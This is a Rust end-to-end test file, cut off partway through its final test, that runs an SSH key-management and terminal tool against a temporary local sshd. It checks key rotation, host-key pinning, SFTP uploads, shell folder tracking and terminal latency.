#![cfg(unix)]
//! End-to-end tests against a real OpenSSH `sshd` started on a random port with a
//! throw-away system user. Skipped automatically when sshd / root is unavailable.

mod common;
use ess_core::keys::{authorized_line, generate_key, key_blob};
use ess_core::model::{NewServer, VaultData};
use ess_core::rotate::{rotate_key, Outcome, RotateOptions};
use ess_core::Error;
use ess_ssh::{
    download, Browser, DownloadReport, DownloadRequest, SaveRequest, SearchKind, Seen,
    create_vimrc, cwd_tracking_installed, install_cwd_tracking, open_terminal, open_terminal_with, plan_local, remove_cwd_tracking,
    remove_vimrc, scan_host_key, start_forward, upload, ForwardPhase,
    OpenOptions, Overwrite, Plan, Progress, SshExecutor, TerminalEvent, Timeouts, Tracking, UploadReport, UploadRequest, ViState, VimrcOutcome,
};
use std::sync::atomic::{AtomicBool, Ordering};

const TRACK: OpenOptions = OpenOptions { ensure_tracking: true, probe_vi: false, fix_vi: false };
use std::net::TcpListener;
use std::path::Path;
use std::process::{Child, Command, Stdio};
use std::time::Duration;

struct Sshd {
    child: Child,
    user: String,
    home: String,
    port: u16,
    _dir: tempfile::TempDir,
}

impl Drop for Sshd {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
        // The per-connection sshd processes of this user can outlive the master for a moment, and
        // `userdel` refuses to remove a user that still has a process. End them and force the removal,
        // otherwise every run leaves a stray account behind.
        let _ = Command::new("pkill").args(["-KILL", "-u", &self.user]).output();
        let _ = Command::new("userdel").args(["-f", "-r", &self.user]).output();
        let _ = std::fs::remove_file(format!("/etc/sudoers.d/ess-test-{}", self.user));
    }
}

fn sh(cmd: &str) {
    let st = Command::new("sh").arg("-c").arg(cmd).status().unwrap();
    assert!(st.success(), "failed: {cmd}");
}

fn start_sshd(initial_pub: &str) -> Option<Sshd> {
    start_sshd_conf(initial_pub, "")
}

/// How long a change waits to be confirmed before the server undoes it. Short, so that the test of the undoing is
/// quick; a slow test machine can be given more.
fn restore_secs() -> u32 {
    std::env::var("ESS_TEST_RESTORE_SECS").ok().and_then(|v| v.parse().ok()).unwrap_or(8)
}

/// `extra` is appended to sshd_config (e.g. `AllowTcpForwarding no`).
/// A port for a test sshd. Not one the system hands out by itself (32768 and up on Linux): a reload closes the
/// listening socket and opens it again, and in between such a port can be taken by an outgoing connection
/// (seen on Oracle Linux 7: "Bind to port … failed: Address already in use", and sshd is gone).
fn free_port_outside_the_ephemeral_range() -> u16 {
    static NEXT: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
    for _ in 0..10_000 {
        let n = NEXT.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let port = 20000 + (std::process::id().wrapping_mul(131).wrapping_add(n * 7) % 10_000) as u16;
        if TcpListener::bind(("127.0.0.1", port)).is_ok() {
            return port;
        }
    }
    panic!("no free port between 20000 and 29999");
}

fn start_sshd_conf(initial_pub: &str, extra: &str) -> Option<Sshd> {
    if !Path::new("/usr/sbin/sshd").exists() || Command::new("id").arg("-u").output().ok()?.stdout != b"0\n" {
        if std::env::var_os("ESS_REQUIRE_REAL").is_some() {
            panic!("ESS_REQUIRE_REAL is set, but sshd or root not available");
        }
        eprintln!("SKIP: sshd or root not available");
        return None;
    }
    let dir = tempfile::tempdir().unwrap();
    static N: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
    let user = format!("esst{}x{}", std::process::id(), N.fetch_add(1, std::sync::atomic::Ordering::SeqCst));
    sh(&format!("useradd -m -s /bin/bash {user} && usermod -p '*' {user}"));
    let home = format!("/home/{user}");
    // A login shell reads ~/.bashrc only through the first of ~/.bash_profile, ~/.bash_login, ~/.profile that exists. Images
    // differ (some ship no such file, some ship a .bash_profile that never mentions .bashrc), and either would hide every
    // rc-file feature under test; make sure the file bash really reads pulls in .bashrc, like Ubuntu's stock .profile does.
    // some images give a new account no .bashrc at all
    sh(&format!("[ -e {home}/.bashrc ] || {{ : > {home}/.bashrc && chown {user}: {home}/.bashrc; }}"));
    sh(&format!(
        "cd {home} && f=.profile; for c in .bash_profile .bash_login .profile; do if [ -e \"$c\" ]; then f=\"$c\"; break; fi; done; \
         grep -qs bashrc \"$f\" || printf '%s\\n' 'if [ -n \"$BASH_VERSION\" ] && [ -f \"$HOME/.bashrc\" ]; then . \"$HOME/.bashrc\"; fi' >> \"$f\"; \
         chown {user}: \"$f\""
    ));
    sh(&format!(
        "mkdir -p {home}/.ssh && chmod 700 {home}/.ssh && cat > {home}/.ssh/authorized_keys <<'EOF'\n{initial_pub}\nEOF\n\
         chmod 600 {home}/.ssh/authorized_keys && chown -R {user}: {home}/.ssh"
    ));
    let d = dir.path().display().to_string();
    sh(&format!("ssh-keygen -q -t ed25519 -N '' -f {d}/host_key"));
    sh("mkdir -p /run/sshd");
    std::fs::create_dir_all(format!("{d}/sshd_config.d")).unwrap();
    let extra = extra.replace("{d}", &d);
    let extra = extra.as_str();

    // "Pick a free port, then start sshd on it" must not interleave between parallel tests: another test
    // could be handed the same port number, and then "something accepts connections on that port" would
    // be mistaken for "my sshd is up" until the other sshd exits (a rare, random `Connection refused`).
    // So start-up is serialised, and we only accept the port when OUR sshd process is still alive.
    static STARTUP: std::sync::Mutex<()> = std::sync::Mutex::new(());
    let _guard = STARTUP.lock().unwrap_or_else(|e| e.into_inner());
    for attempt in 1..=5 {
        let port = free_port_outside_the_ephemeral_range();
        let pen = common::loopback_exemption();
        let inc = common::include_line(&d);
        std::fs::write(
            format!("{d}/sshd_config"),
            format!(
                "{inc}Port {port}\n{pen}ListenAddress 127.0.0.1\nHostKey {d}/host_key\nPidFile {d}/sshd.own.pid\n\
                 {extra}\nPasswordAuthentication no\nPubkeyAuthentication yes\nUsePAM no\nStrictModes yes\n\
                 AllowUsers {user}\nLogLevel ERROR\nSubsystem sftp /usr/lib/openssh/sftp-server\n"
            ),
        )
        .unwrap();
        let mut child = Command::new("/usr/sbin/sshd")
            .args(["-D", "-e", "-f", &format!("{d}/sshd_config")])
            .stdout(Stdio::null())
            // what this sshd says is kept where ESS_TEST_SSHD_LOG names a folder (to see why one went away)
            .stderr(match std::env::var_os("ESS_TEST_SSHD_LOG") {
                Some(to) => std::fs::File::create(Path::new(&to).join(format!("sshd-{port}.log"))).map(Stdio::from).unwrap(),
                None => Stdio::null(),
            })
            .spawn()
            .unwrap();
        // SUSE's sshd removes its pid file on every reload and, under -D, writes none back: the reload reads one of our own
        std::fs::write(format!("{d}/sshd.pid"), child.id().to_string()).unwrap();
        for _ in 0..100 {
            if let Ok(Some(status)) = child.try_wait() {
                eprintln!("sshd exited early ({status}) on port {port}, attempt {attempt}: port was taken, retrying");
                break;
            }
            if std::net::TcpStream::connect(("127.0.0.1", port)).is_ok() && matches!(child.try_wait(), Ok(None)) {
                return Some(Sshd { child, user, home, port, _dir: dir });
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        let _ = child.kill();
        let _ = child.wait();
    }
    panic!("sshd did not start after 5 attempts");
}

fn authorized(s: &Sshd) -> String {
    std::fs::read_to_string(format!("{}/.ssh/authorized_keys", s.home)).unwrap()
}

fn rt() -> tokio::runtime::Runtime {
    tokio::runtime::Builder::new_multi_thread().enable_all().build().unwrap()
}

fn fixture(initial_pub_override: Option<&str>) -> Option<(Sshd, VaultData, String)> {
    fixture_conf(initial_pub_override, "")
}

fn fixture_conf(initial_pub_override: Option<&str>, sshd_extra: &str) -> Option<(Sshd, VaultData, String)> {
    let key = generate_key("it", 1_700_000_000).unwrap();
    let sshd = start_sshd_conf(initial_pub_override.unwrap_or(&key.public_openssh), sshd_extra)?;
    let mut data = VaultData::default();
    let kid = data.add_key(key);
    let host_key = rt()
        .block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(5)))
        .unwrap();
    let sid = data
        .add_server(NewServer {
            name: "local".into(),
            host: "127.0.0.1".into(),
            port: sshd.port,
            user: sshd.user.clone(),
            key_id: kid,
            tags: vec![],
            authorized_options: Some("from=\"127.0.0.1\"".into()),
        })
        .unwrap();
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some(host_key.fingerprint);
    Some((sshd, data, sid))
}

#[test]
fn scan_reports_the_same_fingerprint_as_ssh_keygen() {
    let Some((sshd, data, _)) = fixture(None) else { return };
    let expected = String::from_utf8(
        Command::new("ssh-keygen").args(["-lf", &format!("{}/host_key.pub", sshd._dir.path().display())]).output().unwrap().stdout,
    )
    .unwrap();
    let fp = data.servers[0].host_key_fingerprint.clone().unwrap();
    // (ssh-keygen before OpenSSH 6.8 only prints MD5, which there is nothing to compare with)
    if expected.contains("SHA256:") {
        assert!(expected.contains(&fp), "ssh-keygen says {expected}, we say {fp}");
    }
}

#[test]
fn rotation_over_real_ssh_replaces_the_key_and_keeps_access() {
    // Seed the server with the key *including* the server-side option, as a rotation would.
    let seed = generate_key("seed", 1_700_000_000).unwrap();
    let Some((sshd, mut data, sid)) = fixture(Some(&authorized_line(&seed.public_openssh, Some("from=\"127.0.0.1\"")).unwrap())) else { return };
    // make the vault's key be the seeded one
    data.keys[0] = seed;
    let old_id = data.keys[0].id.clone();
    data.servers[0].key_id = old_id.clone();
    let old_blob = key_blob(&data.keys[0].public_openssh).unwrap();

    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let report = rotate_key(&mut data, &old_id, &exec, &RotateOptions::new(1_800_000_000), &mut |_| Ok(())).unwrap();

    assert!(report.is_clean(), "{report:#?}");
    let new_id = report.new_key_id.clone().unwrap();
    let new_blob = key_blob(&data.key(&new_id).unwrap().public_openssh).unwrap();
    let file = authorized(&sshd);
    assert!(file.contains(&new_blob), "new key installed");
    assert!(!file.contains(&old_blob), "old key removed");
    assert!(file.contains("from=\"127.0.0.1\" ssh-ed25519"), "server-side option installed: {file}");
    assert_eq!(file.lines().count(), 1, "{file}");
    assert_eq!(data.server(&sid).unwrap().key_id, new_id);
    // file modes preserved
    let mode = std::fs::metadata(format!("{}/.ssh/authorized_keys", sshd.home)).unwrap();
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(mode.permissions().mode() & 0o777, 0o600);

    // The old key is really dead and the new one works.
    use ess_core::rotate::RemoteExecutor;
    let server = data.server(&sid).unwrap().clone();
    assert!(exec.verify(&server, data.key(&new_id).unwrap(), &[]).is_ok());
    assert!(exec.verify(&server, data.key(&old_id).unwrap(), &[]).is_err());

    // A second rotation (new -> newer) also works.
    let r2 = rotate_key(&mut data, &new_id, &exec, &RotateOptions::new(1_900_000_000), &mut |_| Ok(())).unwrap();
    assert!(r2.is_clean(), "{r2:#?}");
}

#[test]
fn rotation_survives_authorized_keys_without_trailing_newline_and_keeps_other_keys() {
    let key = generate_key("it", 1).unwrap();
    let other = generate_key("someone-else", 1).unwrap();
    // no trailing newline, an unrelated key we must not touch
    let content = format!("{}\n{}", other.public_openssh, key.public_openssh);
    let Some((sshd, mut data, _)) = fixture(None) else { return };
    std::fs::write(format!("{}/.ssh/authorized_keys", sshd.home), content.trim_end()).unwrap();
    // make `key` the vault key and (re)authorize it in the file
    data.keys[0] = key;
    let old_id = data.keys[0].id.clone();
    data.servers[0].key_id = old_id.clone();
    data.servers[0].authorized_options = None;

    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let report = rotate_key(&mut data, &old_id, &exec, &RotateOptions::new(5), &mut |_| Ok(())).unwrap();
    assert!(report.is_clean(), "{report:#?}");
    let file = authorized(&sshd);
    assert!(file.contains(&key_blob(&other.public_openssh).unwrap()), "foreign key preserved:\n{file}");
    assert_eq!(file.lines().count(), 2, "{file}");
}

#[test]
fn unreachable_or_unauthorized_server_fails_cleanly_and_keeps_old_key() {
    let Some((sshd, mut data, _)) = fixture(None) else { return };
    // Wrong key in the vault: the server will reject authentication.
    let bogus = generate_key("bogus", 1).unwrap();
    let bogus_id = data.add_key(bogus);
    data.servers[0].key_id = bogus_id.clone();
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let report = rotate_key(&mut data, &bogus_id, &exec, &RotateOptions::new(5), &mut |_| Ok(())).unwrap();
    assert!(matches!(report.servers[0].outcome, Outcome::Failed { .. }), "{report:#?}");
    assert_eq!(data.servers[0].key_id, bogus_id);
    assert_eq!(data.keys.len(), 2, "unused new key discarded");
    drop(sshd);
}

#[test]
fn changed_or_missing_host_key_is_refused() {
    let Some((_sshd, mut data, sid)) = fixture(None) else { return };
    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    use ess_core::rotate::RemoteExecutor;
    let key = data.keys[0].clone();

    data.server_mut(&sid).unwrap().host_key_fingerprint = Some("SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA".into());
    let err = exec.verify(data.server(&sid).unwrap(), &key, &[]).unwrap_err();
    assert!(matches!(err, Error::HostKey(ref m) if m.contains("CHANGED")), "{err}");

    data.server_mut(&sid).unwrap().host_key_fingerprint = None;
    let err = exec.verify(data.server(&sid).unwrap(), &key, &[]).unwrap_err();
    assert!(matches!(err, Error::HostKey(ref m) if m.contains("not trusted")), "{err}");
}

#[test]
fn connection_refused_is_reported_not_hung() {
    let key = generate_key("k", 1).unwrap();
    let mut data = VaultData::default();
    let kid = data.add_key(key.clone());
    let port = TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port(); // closed again
    let sid = data
        .add_server(NewServer { name: "gone".into(), host: "127.0.0.1".into(), port, user: "x".into(), key_id: kid, tags: vec![], authorized_options: None })
        .unwrap();
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some("SHA256:x".into());
    let exec = SshExecutor::new(Timeouts { connect: Duration::from_secs(3), command: Duration::from_secs(3) }).unwrap();
    use ess_core::rotate::RemoteExecutor;
    assert!(exec.verify(data.server(&sid).unwrap(), &key, &[]).is_err());
}

#[test]
fn interactive_terminal_runs_commands_and_resizes() {
    let Some((sshd, data, sid)) = fixture(None) else { return };
    let server = data.server(&sid).unwrap().clone();
    let key = data.keys[0].clone();
    let user = sshd.user.clone();

    rt().block_on(async {
        let (h, mut rx) = open_terminal(&server, &key, &[], 80, 24, Timeouts::default()).await.unwrap();
        let mut out = String::new();
        let mut exit = None;
        let deadline = tokio::time::Instant::now() + Duration::from_secs(10);

        // Read events until `needle` shows up in the output (or the session ends).
        async fn until(
            rx: &mut tokio::sync::mpsc::Receiver<TerminalEvent>,
            out: &mut String,
            exit: &mut Option<u32>,
            needle: &str,
            deadline: tokio::time::Instant,
        ) {
            while !out.contains(needle) {
                match tokio::time::timeout_at(deadline, rx.recv()).await {
                    Ok(Some(TerminalEvent::Data(d))) => out.push_str(&String::from_utf8_lossy(&d)),
                    Ok(Some(TerminalEvent::Exit(c))) => *exit = c,
                    Ok(Some(TerminalEvent::Closed)) | Ok(None) => return,
                    Err(_) => panic!("timeout waiting for {needle:?}, output so far:\n{out}"),
                }
            }
        }

        h.write(b"echo MARK$((20+22)); whoami; echo SZ $(stty size)\n".to_vec()).await.unwrap();
        until(&mut rx, &mut out, &mut exit, "SZ 24 80", deadline).await;
        assert!(out.contains("MARK42"), "{out}");
        assert!(out.contains(&user), "{out}");

        h.resize(120, 40).await.unwrap();
        tokio::time::sleep(Duration::from_millis(200)).await;
        h.write(b"echo SZ2 $(stty size); exit 3\n".to_vec()).await.unwrap();
        until(&mut rx, &mut out, &mut exit, "SZ2 40 120", deadline).await;

        // drain until the session closes
        loop {
            match tokio::time::timeout_at(deadline, rx.recv()).await {
                Ok(Some(TerminalEvent::Exit(c))) => exit = c,
                Ok(Some(TerminalEvent::Closed)) | Ok(None) => break,
                Ok(Some(TerminalEvent::Data(_))) => {}
                Err(_) => panic!("session did not close"),
            }
        }
        assert_eq!(exit, Some(3));
    });
}

// ---- SFTP upload --------------------------------------------------------------------------

struct Up {
    sshd: Sshd,
    server: ess_core::model::Server,
    key: ess_core::model::KeyEntry,
}

fn up_fixture() -> Option<Up> {
    let (sshd, data, sid) = fixture(None)?;
    let server = data.server(&sid).unwrap().clone();
    let key = data.keys[0].clone();
    Some(Up { sshd, server, key })
}

fn req<'a>(plan: &'a Plan, dest: &'a str, policy: Overwrite) -> UploadRequest<'a> {
    UploadRequest { plan, dest, policy, timeouts: Timeouts::default() }
}

fn do_upload(u: &Up, paths: &[std::path::PathBuf], dest: &str, policy: Overwrite) -> (UploadReport, Vec<Progress>) {
    let plan = plan_local(paths).unwrap();
    let mut seen: Vec<Progress> = vec![];
    let cancel = AtomicBool::new(false);
    let report = rt()
        .block_on(upload(&u.server, &u.key, &[], &req(&plan, dest, policy), &cancel, &mut |p| seen.push(p.clone())))
        .unwrap();
    (report, seen)
}

fn home(u: &Up) -> std::path::PathBuf {
    std::path::PathBuf::from(&u.sshd.home)
}

fn leftover_parts(dir: &std::path::Path) -> Vec<String> {
    let mut out = vec![];
    for e in std::fs::read_dir(dir).unwrap().flatten() {
        let n = e.file_name().to_string_lossy().into_owned();
        if n.contains(".ess-part") {
            out.push(n);
        }
        if e.path().is_dir() {
            out.extend(leftover_parts(&e.path()));
        }
    }
    out
}

#[test]
fn sftp_uploads_a_file_with_monotonic_progress_and_no_temp_leftovers() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("big.bin");
    let data: Vec<u8> = (0..1_300_000u32).map(|i| (i % 251) as u8).collect();
    std::fs::write(&f, &data).unwrap();

    let (r, seen) = do_upload(&u, &[f], "~", Overwrite::Skip);
    assert_eq!((r.uploaded, r.failed.len(), r.cancelled), (1, 0, false), "{r:?}");
    assert_eq!(r.dest, u.sshd.home);
    assert_eq!(std::fs::read(home(&u).join("big.bin")).unwrap(), data, "content identical");
    assert!(leftover_parts(&home(&u)).is_empty());

    assert!(seen.len() >= 4, "progress reported per chunk, got {}", seen.len());
    assert!(seen.windows(2).all(|w| w[0].bytes_done <= w[1].bytes_done), "monotonic");
    let last = seen.last().unwrap();
    assert_eq!((last.bytes_done, last.bytes_total, last.files_done), (1_300_000, 1_300_000, 1));
    // the file must belong to the login user, not root
    use std::os::unix::fs::MetadataExt;
    let owner = std::fs::metadata(home(&u).join("big.bin")).unwrap().uid();
    assert_eq!(owner, std::fs::metadata(&u.sshd.home).unwrap().uid());
}

#[test]
fn sftp_uploads_a_folder_tree_with_unicode_and_spaces_into_a_new_destination() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().join("내 프로젝트");
    std::fs::create_dir_all(root.join("src/하위 폴더")).unwrap();
    std::fs::create_dir_all(root.join("empty")).unwrap();
    std::fs::write(root.join("README 한글.md"), "hello").unwrap();
    std::fs::write(root.join("src/하위 폴더/main.rs"), "fn main() {}").unwrap();

    let (r, _) = do_upload(&u, &[root], "~/deploy dir/v 1", Overwrite::Skip);
    assert_eq!((r.uploaded, r.failed.len()), (2, 0), "{r:?}");
    let base = home(&u).join("deploy dir/v 1/내 프로젝트");
    assert_eq!(std::fs::read_to_string(base.join("README 한글.md")).unwrap(), "hello");
    assert_eq!(std::fs::read_to_string(base.join("src/하위 폴더/main.rs")).unwrap(), "fn main() {}");
    assert!(base.join("empty").is_dir(), "empty folders are kept");
}

#[test]
fn sftp_skip_keeps_existing_files_and_replace_overwrites_them() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("conf.txt");
    std::fs::write(&f, "NEW").unwrap();
    std::fs::write(home(&u).join("conf.txt"), "OLD").unwrap();
    // chown so the login user may replace it
    sh(&format!("chown {0}: {1}/conf.txt", u.sshd.user, u.sshd.home));

    let (r, seen) = do_upload(&u, std::slice::from_ref(&f), "~", Overwrite::Skip);
    assert_eq!((r.uploaded, r.skipped_existing), (0, 1));
    assert_eq!(std::fs::read_to_string(home(&u).join("conf.txt")).unwrap(), "OLD");
    assert_eq!(seen.last().unwrap().bytes_done, 3, "skipped files still advance the bar");

    let (r, _) = do_upload(&u, &[f], "~", Overwrite::Replace);
    assert_eq!((r.uploaded, r.skipped_existing, r.failed.len()), (1, 0, 0), "{r:?}");
    assert_eq!(std::fs::read_to_string(home(&u).join("conf.txt")).unwrap(), "NEW");
    assert!(leftover_parts(&home(&u)).is_empty());
}

#[test]
fn sftp_reports_per_file_failures_without_aborting_or_panicking() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("x.txt");
    std::fs::write(&f, "x").unwrap();

    // a directory is in the way of the file name
    std::fs::create_dir(home(&u).join("x.txt")).unwrap();
    sh(&format!("chown {0}: {1}/x.txt", u.sshd.user, u.sshd.home));
    let (r, _) = do_upload(&u, std::slice::from_ref(&f), "~", Overwrite::Replace);
    assert_eq!(r.uploaded, 0);
    assert!(r.failed[0].error.contains("folder"), "{r:?}");

    // destination the login user may not write to
    let plan = plan_local(&[f]).unwrap();
    let cancel = AtomicBool::new(false);
    let res = rt().block_on(upload(&u.server, &u.key, &[], &req(&plan, "/proc/nope", Overwrite::Skip), &cancel, &mut |_| {}));
    assert!(res.is_err() || !res.unwrap().failed.is_empty(), "must fail cleanly");
}

#[test]
fn sftp_cancel_stops_midway_and_keeps_only_a_hidden_temporary_file() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("huge.bin");
    std::fs::write(&f, vec![7u8; 40_000_000]).unwrap();
    let plan = plan_local(&[f]).unwrap();

    let cancel = AtomicBool::new(false);
    let mut chunks = 0;
    let report = rt()
        .block_on(upload(&u.server, &u.key, &[], &req(&plan, "~", Overwrite::Skip), &cancel, &mut |_| {
            chunks += 1;
            if chunks == 3 {
                cancel.store(true, Ordering::Relaxed);
            }
        }))
        .unwrap();
    assert!(report.cancelled, "{report:?}");
    assert_eq!(report.uploaded, 0);
    assert!(!home(&u).join("huge.bin").exists(), "final name must not exist");
    // what was sent so far stays for the next attempt, under a hidden name with its sidecar
    let mut left = leftover_parts(&home(&u));
    left.sort();
    assert_eq!(left, [".huge.bin.ess-part", ".huge.bin.ess-part.json"]);
    assert_eq!(report.kept_partial, ["huge.bin"]);
    assert!(chunks < 100, "stopped early, saw {chunks} chunks");
}

#[test]
fn sftp_refuses_unpinned_or_changed_host_keys() {
    let Some(mut u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("a.txt");
    std::fs::write(&f, "a").unwrap();
    let plan = plan_local(&[f]).unwrap();
    let cancel = AtomicBool::new(false);
    let try_upload = |srv: &ess_core::model::Server| {
        rt().block_on(upload(srv, &u.key, &[], &req(&plan, "~", Overwrite::Skip), &cancel, &mut |_| {}))
    };
    u.server.host_key_fingerprint = Some("SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA".into());
    assert!(matches!(try_upload(&u.server), Err(Error::HostKey(m)) if m.contains("CHANGED")));
    u.server.host_key_fingerprint = None;
    assert!(matches!(try_upload(&u.server), Err(Error::HostKey(m)) if m.contains("not trusted")));
    assert!(!home(&u).join("a.txt").exists());
}

// ---- folder tracking (OSC 7) --------------------------------------------------------------

fn as_user(u: &Up, cmd: &str) -> String {
    let out = Command::new("su").args(["-s", "/bin/bash", &u.sshd.user, "-c", cmd]).output().unwrap();
    String::from_utf8_lossy(&out.stdout).into_owned()
}

#[test]
fn cwd_tracking_installs_works_and_removes_cleanly() {
    let Some(u) = up_fixture() else { return };
    let rc = home(&u).join(".bashrc");
    let original = std::fs::read_to_string(&rc).unwrap();
    let t = Timeouts::default();

    assert!(!rt().block_on(cwd_tracking_installed(&u.server, &u.key, &[], t)).unwrap());
    rt().block_on(install_cwd_tracking(&u.server, &u.key, &[], t)).unwrap();
    rt().block_on(install_cwd_tracking(&u.server, &u.key, &[], t)).unwrap(); // idempotent
    assert!(rt().block_on(cwd_tracking_installed(&u.server, &u.key, &[], t)).unwrap());
    let text = std::fs::read_to_string(&rc).unwrap();
    assert!(text.starts_with(&original), "existing content untouched");
    assert_eq!(text.matches("EasySecureSSH cwd tracking >>>").count(), 1);
    assert!(home(&u).join(".bashrc.ess-backup").exists());

    // A real interactive bash of that user now reports its directory at the prompt.
    sh(&format!("mkdir -p '{h}/work dir' && chown {u}: '{h}/work dir'", h = u.sshd.home, u = u.sshd.user));
    let out = as_user(&u, "cd \"$HOME/work dir\" && bash -i -c '__ess_osc7' 2>/dev/null");
    assert!(out.contains("\x1b]7;file://") && out.contains("/work%20dir\x1b\\"), "{out:?}");

    rt().block_on(remove_cwd_tracking(&u.server, &u.key, &[], t)).unwrap();
    assert!(!rt().block_on(cwd_tracking_installed(&u.server, &u.key, &[], t)).unwrap());
    assert_eq!(std::fs::read_to_string(&rc).unwrap(), original, ".bashrc is back to the original");
}

// ---- auto-install of folder tracking when a terminal opens ---------------------------------

/// Read terminal output until `needle` appears (or fail after a timeout).
async fn read_until(rx: &mut tokio::sync::mpsc::Receiver<TerminalEvent>, out: &mut String, needle: &str) {
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
    while !out.contains(needle) {
        match tokio::time::timeout_at(deadline, rx.recv()).await {
            Ok(Some(TerminalEvent::Data(d))) => out.push_str(&String::from_utf8_lossy(&d)),
            Ok(Some(_)) => {}
            Ok(None) | Err(_) => panic!("never saw {needle:?}; output so far:\n{out:?}"),
        }
    }
}

#[test]
fn opening_a_terminal_installs_folder_tracking_once_and_the_first_prompt_reports_the_directory() {
    let Some(u) = up_fixture() else { return };
    let t = Timeouts::default();
    let rc = home(&u).join(".bashrc");
    let original = std::fs::read_to_string(&rc).unwrap();

    rt().block_on(async {
        // 1st connection: installed, and it takes effect for THIS shell already.
        let mut o = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, TRACK).await.unwrap();
        assert_eq!(o.tracking, Tracking::Installed);
        let mut out = String::new();
        read_until(&mut o.events, &mut out, "\x1b]7;file://").await;
        assert!(out.contains(&format!("{}\x1b\\", u.sshd.home)), "first prompt reports the home folder: {out:?}");
        o.handle.write(b"cd /tmp\n".to_vec()).await.unwrap();
        read_until(&mut o.events, &mut out, "/tmp\x1b\\").await;
        o.handle.close().await;

        // 2nd connection: nothing to do, nothing touched.
        let o2 = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, TRACK).await.unwrap();
        assert_eq!(o2.tracking, Tracking::AlreadyPresent);
        o2.handle.close().await;

        // Switched off: the server is not touched at all.
        let o3 = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, OpenOptions::default()).await.unwrap();
        assert_eq!(o3.tracking, Tracking::Skipped);
        o3.handle.close().await;
    });

    let text = std::fs::read_to_string(&rc).unwrap();
    assert!(text.starts_with(&original), "existing .bashrc content untouched");
    assert_eq!(text.matches("EasySecureSSH cwd tracking >>>").count(), 1, "installed exactly once");
}

#[test]
fn opening_a_terminal_without_the_request_never_modifies_the_server() {
    let Some(u) = up_fixture() else { return };
    let rc = home(&u).join(".bashrc");
    let before = std::fs::read_to_string(&rc).unwrap();
    rt().block_on(async {
        let o = open_terminal_with(&u.server, &u.key, &[], 80, 24, Timeouts::default(), OpenOptions::default()).await.unwrap();
        assert_eq!(o.tracking, Tracking::Skipped);
        o.handle.close().await;
    });
    assert_eq!(std::fs::read_to_string(&rc).unwrap(), before);
    assert!(!home(&u).join(".bashrc.ess-backup").exists());
}

#[test]
fn a_server_that_cannot_be_modified_still_gives_a_working_terminal() {
    let Some(u) = up_fixture() else { return };
    // Make .bashrc and the home directory unwritable for the login user.
    sh(&format!("chown root:root {h}/.bashrc && chmod 444 {h}/.bashrc && chown root:root {h} && chmod 755 {h}", h = u.sshd.home));
    rt().block_on(async {
        let mut o = open_terminal_with(&u.server, &u.key, &[], 80, 24, Timeouts::default(), TRACK).await.unwrap();
        assert!(matches!(o.tracking, Tracking::Failed(_)), "{:?}", o.tracking);
        o.handle.write(b"echo STILL-WORKS-$((6*7))\n".to_vec()).await.unwrap();
        let mut out = String::new();
        read_until(&mut o.events, &mut out, "STILL-WORKS-42").await;
        o.handle.close().await;
    });
    sh(&format!("chown {u}: {h} {h}/.bashrc", u = u.sshd.user, h = u.sshd.home));
}

// ---- latency ---------------------------------------------------------------------------------

#[test]
fn a_keystroke_round_trip_over_the_terminal_is_fast() {
    let Some(u) = up_fixture() else { return };
    rt().block_on(async {
        let mut o = open_terminal_with(&u.server, &u.key, &[], 80, 24, Timeouts::default(), OpenOptions::default()).await.unwrap();
        let mut out = String::new();
        read_until(&mut o.events, &mut out, "$ ").await; // wait for the first prompt
        o.handle.write(b"cat\n".to_vec()).await.unwrap();
        tokio::time::sleep(Duration::from_millis(300)).await;
        while let Ok(Some(TerminalEvent::Data(_))) = tokio::time::timeout(Duration::from_millis(50), o.events.recv()).await {}

        let mut times = vec![];
        for _ in 0..200 {
            let t0 = std::time::Instant::now();
            o.handle.write(b"x".to_vec()).await.unwrap();
            loop {
                match tokio::time::timeout(Duration::from_secs(5), o.events.recv()).await {
                    Ok(Some(TerminalEvent::Data(d))) if d.contains(&b'x') => break,
                    Ok(Some(_)) => {}
                    other => panic!("no echo within 5s: {other:?}"),
                }
            }
            times.push(t0.elapsed());
        }
        times.sort();
        let (p50, p95, max) = (times[100], times[190], times[199]);
        println!("keystroke round trip over loopback: p50={p50:?} p95={p95:?} max={max:?}");
        assert!(p95 < Duration::from_millis(100), "p95 too slow: {p95:?}");
        o.handle.close().await;
    });
}

// ---- vi in Vi-compatible mode (Debian's default `vi` is vim-tiny) -----------------------------

/// Puts a Debian-style `vi` first on the sshd sessions' PATH for one test, and removes it afterwards.
struct ViShim(std::path::PathBuf);
impl Drop for ViShim {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

#[test]
fn vi_compatible_mode_is_detected_fixed_and_undone_over_ssh() {
    let Some(u) = up_fixture() else { return };
    let vim = Path::new("/usr/bin/vim");
    let shim = Path::new("/usr/local/bin/vi");
    if !vim.exists() || shim.exists() {
